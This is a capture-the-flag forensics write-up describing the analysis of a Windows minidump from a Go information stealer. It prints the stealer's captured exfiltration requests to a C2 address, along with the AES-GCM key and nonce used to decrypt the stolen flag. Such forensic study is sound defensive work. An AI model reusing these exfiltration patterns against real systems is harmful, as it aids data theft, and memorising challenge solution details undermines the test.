# Weird Stealer

Category: Digital Forensic
Points: 238
Status: Solved

## Summary

The provided artifact is a Windows minidump of a Go stealer process. The process read `C:\Users\SERV\Documents\flag.txt`, encrypted data with AES-GCM, and exfiltrated it to a local C2 endpoint. The flag is recovered by carving the encrypted `/checksum` request from memory and decrypting it with the AES key and nonce found in the dump.

## Approach

1. Extract `stealer.DMP` from `stealer.zip`.
2. Use `strings`/`xxd` to identify interesting file paths and HTTP requests.
3. Locate the `/checksum` request body in the dump.
4. Decrypt the 72-byte `/checksum` payload as AES-256-GCM.

## Analysis

```bash
unzip files/stealer.zip -d files
file files/stealer.DMP
```

The dump is a Windows minidump for:

```text
C:\Users\SERV\Desktop\stealer.exe
```

Searching strings reveals that the stealer accessed the flag file:

```bash
strings -a -el files/stealer.DMP | grep -i flag
```

Important artifact:

```text
C:\Users\SERV\Documents\flag.txt
```

The dump also contains HTTP request artifacts:

```text
POST /upload HTTP/1.1
Host: 172.20.180.135:1337
Content-Length: 2128303

POST /checksum HTTP/1.1
Host: 172.20.180.135:1337
Content-Length: 72
```

The `/upload` body is large encrypted exfiltrated data. The smaller `/checksum` body is enough to recover the flag.

Near the flag path and crypto routines, the AES-GCM key was found:

```text
848e69c1783a4ca1b27d85cbefa785cb0a5e3fc49d3576766985e99189ef7645
```

The `/checksum` request body is 72 bytes. Its first 12 bytes are the AES-GCM nonce:

```text
9165a0312c206893d55d06cd
```

AES-GCM uses a 16-byte authentication tag, so the layout is:

```text
nonce[12] || ciphertext || tag[16]
```

## Solution

Run:

```bash
python3 solve.py
```

## Flag

```text
[REDACTED]
```

## Lessons Learned

- Minidumps can preserve plaintext paths, HTTP buffers, keys, nonces, and encrypted request bodies.
- For AES-GCM, check whether the nonce is prepended to the ciphertext before decrypting.
